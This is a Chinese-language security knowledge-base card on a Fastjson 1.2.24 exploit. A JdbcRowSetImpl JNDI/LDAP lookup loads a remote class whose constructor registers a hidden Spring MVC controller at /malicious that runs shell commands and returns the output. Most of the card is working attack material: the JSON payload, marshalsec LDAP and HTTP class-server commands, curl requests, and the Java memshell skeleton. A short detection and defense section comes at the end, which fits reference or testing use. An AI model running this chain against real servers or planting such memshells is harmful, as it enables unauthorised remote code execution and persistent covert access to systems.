---
id: web-java-deser-fastjson-1224-jdbcrowset-jndi-spring-controller-memshell
title: Fastjson 1.2.24 JdbcRowSetImpl JNDI 远程类构造器执行：注册 Spring MVC Controller 内存马（/malicious?cmd= 回显）
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-1224-jdbcrowset-jndi-controller-memshell
tags:
- java
- fastjson
- jndi
- ldap
- memshell
- spring-mvc
- registermapping
- deserialization
- persistence
cve: []
severity: critical
confidence: high
affected_versions: fastjson <= 1.2.24
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V869
  verified_at: '2026-11-16T18:28:12+08:00'
  notes: 已对照原文全文核对（原文无本地图片，图片为外链未落盘）：fastjson 1.2.24 默认 AutoType、JdbcRowSetImpl dataSourceName+autoCommit 触发 LDAP lookup、marshalsec LDAPRefServer+http.server 投递、InjectToController 构造器 registerMapping /malicious 回显、带参构造避免递归、annotation-driven 前置条件均与原文一致；已补充 LDAP trustURLCodebase 属性名说明。affected_versions 已按原文 fastjson<=1.2.24 设置；dedup_review 理由成立（jdbc-rowset 卡只到 JNDI 原语，本卡为完整内存马链）。PoC 未在本机执行。
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-1224-jdbcrowset-jndi-spring-controller-memshell/
draft: false
kb_aliases:
- fastjson 1.2.24 注入 Spring 内存马
- JdbcRowSetImpl 内存马
- JNDI 远程类 Controller 内存马
- marshalsec LDAPRefServer 内存马
- registerMapping 构造器注入
---

## 一句话结论

Fastjson ≤ 1.2.24 存在可控的 `JSON.parse` 入口时，发送 `{"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/InjectToController","autoCommit":true}}` 即可让目标 LOOKUP 攻击者 LDAP 服务返回的远程类；该类在加载实例化（构造器执行）时通过 `RequestContextHolder` 取 `DispatcherServlet.CONTEXT`、拿到 `RequestMappingHandlerMapping` 并用 `registerMapping` 注册 `/malicious` 恶意 Controller，`?cmd=` 参数直接回显命令输出，形成不落文件、重启即消失的 Spring 内存马。

## 原理

- **触发点**：fastjson 1.2.24 默认开启 AutoType，`@type` 可指定 `com.sun.rowset.JdbcRowSetImpl`。解析时先 `setDataSourceName("ldap://...")` 只保存字符串，随后 `setAutoCommit(true)` 触发 `getConnection()` → `InitialContext.lookup(dataSourceName)`，形成 JNDI 注入。
- **远程类加载**：LDAP 服务（如 `marshalsec.jndi.LDAPRefServer http://host:8888/#InjectToController`）返回指向攻击者 HTTP 服务的 `Reference`，低版本 JDK（原文 JDK 8u121，远程 codebase 默认可信；原文代码另显式设置了 RMI 的 `com.sun.jndi.rmi.object.trustURLCodebase=true`）会从 codebase 下载 class 并 `newInstance()` 实例化——恶意逻辑放在**构造器**里，因此在反序列化触发的一瞬间即执行，无需 `TemplatesImpl` 那样的 getter 触发链。
- **内存马注册**：构造器内取 Spring 上下文（四种方式中推荐三/四：`RequestContextUtils.getWebApplicationContext(request)` 或 `RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0)`；`ContextLoader.getCurrentWebApplicationContext()` 与 `WebApplicationContextUtils` 链可能拿不到 `RequestMappingHandlerMapping` Bean）。随后：
  1. `context.getBean(RequestMappingHandlerMapping.class)` 取映射器；
  2. 反射取恶意类自己的 `test()` 方法作为 handler method；
  3. `new PatternsRequestCondition("/malicious")` + 空 `RequestMethodsRequestCondition` 组成 `new RequestMappingInfo(url, ms, null, null, null, null, null)`；
  4. `registerMapping(info, handler实例, method)` 运行期注册路由。
- **避免无限递归**：注册用的 handler 实例由带参构造器 `InjectToController("aaa")` 创建（空实现），不再走注册逻辑；无参构造器只用于被 JNDI 实例化那一次。
- **回显**：`test()` 内用 `RequestContextHolder` 取当前 `HttpServletRequest/Response`，读 `cmd`，按 OS 用 `cmd.exe /c` 或 `/bin/sh -c` 起 `ProcessBuilder`，`Scanner` 读进程标准输出写回响应；无 `cmd` 时返回 404 伪装。
- **必要条件**：`<mvc:annotation-driven/>`（或 Spring Boot 自动配置）必须开启，否则容器中没有 `RequestMappingHandlerMapping` Bean，`getBean` 抛异常——作者实测过弹计算器成功但注入失败的场景，debug 定位即此原因。

## 触发条件

- 目标使用 fastjson ≤ 1.2.24（AutoType 默认开），且存在把用户输入交给 `JSON.parse`/`JSON.parseObject` 的入口（原文为 `POST /hello` 的 `code` 参数）。
- 目标 JVM 允许 JNDI 远程 codebase：JDK 8u121 及更早默认允许；原文 HelloController 里还显式设置了 `System.setProperty("com.sun.jndi.rmi.object.trustURLCodebase","true")`（LDAP codebase 对应 `com.sun.jndi.ldap.object.trustURLCodebase`，8u121 默认即为 true）。8u191+ 默认禁止，需换本地工厂 gadget。
- 目标为 Spring MVC（Servlet 栈）且 `RequestMappingHandlerMapping` Bean 存在（annotation-driven 开启）。
- 目标可出网访问攻击者 LDAP（如 9999）与 HTTP class 服务（如 8888）；注册的 `/malicious` 未被网关/过滤器完全阻断。

## 利用步骤

1. 准备恶意类 `InjectToController`（构造器完成注册、`test()` 执行并回显命令），在 IDE 中随项目编译，从 `target/classes` 取 `InjectToController.class`（缺 Spring/Servlet 依赖时 `javac` 直接编译会报找不到包）。
2. `python3 -m http.server 8888` 在 class 所在目录起 HTTP 服务。
3. `java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer http://127.0.0.1:8888/#InjectToController 9999` 起 LDAP 服务。
4. 向 fastjson 入口 POST：`code={"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:9999/InjectToController","autoCommit":true}}`。
5. 请求 `GET /malicious?cmd=whoami` 验证回显；无参数返回 404。

恶意类关键结构：

```java
public class InjectToController {
    public InjectToController() throws Exception {          // JNDI 实例化时执行
        WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes()
            .getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
        RequestMappingHandlerMapping mapping = context.getBean(RequestMappingHandlerMapping.class);
        Method method = InjectToController.class.getMethod("test");
        PatternsRequestCondition url = new PatternsRequestCondition("/malicious");
        RequestMappingInfo info = new RequestMappingInfo(url, new RequestMethodsRequestCondition(), null, null, null, null, null);
        mapping.registerMapping(info, new InjectToController("aaa"), method);   // 带参构造避免递归
    }
    public InjectToController(String aaa) {}
    public void test() throws IOException { /* 取 request/response，ProcessBuilder 执行 cmd 并回显 */ }
}
```

## PoC

```json
{"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:9999/InjectToController","autoCommit":true}}
```

```bash
python3 -m http.server 8888
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer http://127.0.0.1:8888/#InjectToController 9999
curl -s -X POST 'http://target:8080/hello' --data-urlencode 'code={"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:9999/InjectToController","autoCommit":true}}'
curl -s 'http://target:8080/malicious?cmd=whoami'
```

原文测试环境：fastjson 1.2.24、spring-mvc 4.3.28.RELEASE、JDK 8u121。

## 变体与关联

- 同文章还给出 **Interceptor 内存马**变体：构造器中 `context.getBean(RequestMappingHandlerMapping.class)` 后反射 `AbstractHandlerMapping.adaptedInterceptors` 并 `add` 恶意 `HandlerInterceptor`，`preHandle` 里读参数执行命令；该机制已有专卡 [[web-java-framework-spring-mvc-interceptor-memshell]]，不重复记录。
- Controller 注册的通用原理与 SpEL defineClass 投递方式见 [[web-java-framework-spring-mvc-dynamic-controller-memshell]]；fastjson 1.2.47 TemplatesImpl 版见 [[web-java-deser-fastjson-1247-templatesimpl-springcontroller-memshell]]；fastjson 1.2.24 TemplatesImpl 不出网版见 [[web-java-deser-fastjson-1224-templatesimpl-supportnonpublicfield-no-egress]]。
- JdbcRowSetImpl→JNDI 的基础 gadget 见 [[web-java-deser-fastjson-jdbc-rowset]]；低版本远程 codebase 类加载原理见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]；JNDI 投递 Filter/高版本 Interceptor 内存马分别见 [[web-java-deserialization-jndi-tomcat-filter-memshell]]、[[web-java-deserialization-jndi-spring-interceptor-memshell-elprocessor]]。
- 边界：JDK 8u191+/8u181+ 关闭 trustURLCodebase 后远程 class 不可用，需要 BeanFactory+ELProcessor、本地工厂等替代；目标无 Spring MVC 或 annotation-driven 未开启时 `getBean(RequestMappingHandlerMapping.class)` 失败。

## 检测与防御

- 检测：请求体出现 `@type` + `JdbcRowSetImpl`/`dataSourceName` + `ldap://`/`rmi://`；应用进程外连 LDAP/HTTP codebase；`RequestMappingHandlerMapping` 中出现源码里不存在的路由（如 `/malicious`）；class 从非常规 codebase 加载。
- 防御：升级 fastjson 并开启 safeMode/关闭 AutoType；JEP 290/`jdk.jndi.object.trustURLCodebase=false`；限制应用出网；WAF 拦截 `@type` 与 JNDI 协议串；RASP 监控 `registerMapping`/`adaptedInterceptors` 等运行期注册行为，定期 dump 路由与拦截器清单比对源码。
